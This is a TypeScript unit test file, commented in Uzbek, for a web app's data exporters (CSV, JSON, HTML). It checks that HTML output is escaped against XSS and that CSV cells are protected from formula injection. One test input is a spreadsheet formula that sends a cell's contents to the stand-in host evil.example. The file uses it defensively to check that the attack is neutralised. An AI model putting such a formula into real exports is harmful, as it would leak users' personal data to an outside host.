/**
 * 3-topshiriq: Factory Method (eksport formatlari) uchun birlik testlari.
 * Ishga tushirish: npm test -w @sportklub/web
 */
import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { CsvExporter, ExporterFactory, HtmlExporter, JsonExporter, type Exporter } from '../src/lib/export/exporters';

const data = { title: "To'lovlar", header: ['Mijoz', 'Summa', 'Izoh'], rows: [['Ali; Valiyev', 350000, 'ok'], ['<b>X</b>', 1, null]] };

describe('Factory Method: ExporterFactory', () => {
  it('format bo‘yicha to‘g‘ri sinf yaratiladi', () => {
    assert.ok(ExporterFactory.create('csv') instanceof CsvExporter);
    assert.ok(ExporterFactory.create('json') instanceof JsonExporter);
    assert.ok(ExporterFactory.create('html') instanceof HtmlExporter);
    assert.throws(() => ExporterFactory.create('xlsx' as never), /Noma'lum eksport formati/);
  });

  it('CSV: BOM, ";" ajratkich, maxsus belgilar qo‘shtirnoqda', () => {
    const csv = ExporterFactory.create('csv').render(data);
    assert.ok(csv.startsWith('﻿'));
    assert.equal(csv.split('\r\n')[1], '"Ali; Valiyev";350000;ok');
  });

  it('JSON: ustun nomlari kalit bo‘ladi, bo‘sh katak null', () => {
    const json = JSON.parse(ExporterFactory.create('json').render(data));
    assert.deepEqual(json[1], { Mijoz: '<b>X</b>', Summa: 1, Izoh: null });
  });

  it('HTML: sarlavha, yozuvlar soni va XSS himoyasi', () => {
    const html = new HtmlExporter(() => new Date(2026, 11, 2)).render(data);
    assert.match(html, /<h1>To&#39;lovlar<\/h1>/);
    assert.match(html, /02\.12\.2026 · 2 ta yozuv/);
    assert.ok(html.includes('&lt;b&gt;X&lt;/b&gt;') && !html.includes('<b>X</b>'));
  });

  it('yangi format ro‘yxatga olinadi — mijoz kodi o‘zgarmaydi', () => {
    const tsv: Exporter = { format: 'csv', label: 'TSV', extension: 'tsv', mimeType: 'text/tab-separated-values', render: (d) => [d.header, ...d.rows].map((r) => r.join('\t')).join('\n') };
    ExporterFactory.register('csv', () => tsv);
    assert.equal(ExporterFactory.create('csv').extension, 'tsv');
    ExporterFactory.register('csv', () => new CsvExporter());
  });
});

/** 4-topshiriq, 2-band: CSV (formula) in'eksiyasi — OWASP A03. Excel «=», «+», «-», «@» bilan boshlangan katakni formula deb bajaradi. */
describe('Xavfsizlik: CSV formula in’eksiyasi', () => {
  const evil = '=HYPERLINK("http://evil.example/?d="&B2;"Batafsil")';
  const csv = new CsvExporter().render({ title: 'x', header: ['Ism', 'Telefon', 'Qarz', 'Izoh'], rows: [[evil, '+998 90 111 22 33', -350000, '@SUM(1+1)']] });
  const row = csv.split('\r\n')[1]!;

  it('«=» bilan boshlangan matn formula sifatida bajarilmaydi', () => {
    assert.ok(row.startsWith(`"'=HYPERLINK`), row);
  });
  it('«+» va «@» bilan boshlangan matn ham himoyalanadi, sonlar o‘zgarmaydi', () => {
    assert.ok(row.includes(";'+998 90 111 22 33;"), row);
    assert.ok(row.includes(';-350000;'), row);
    assert.ok(row.endsWith(";'@SUM(1+1)"), row);
  });
});
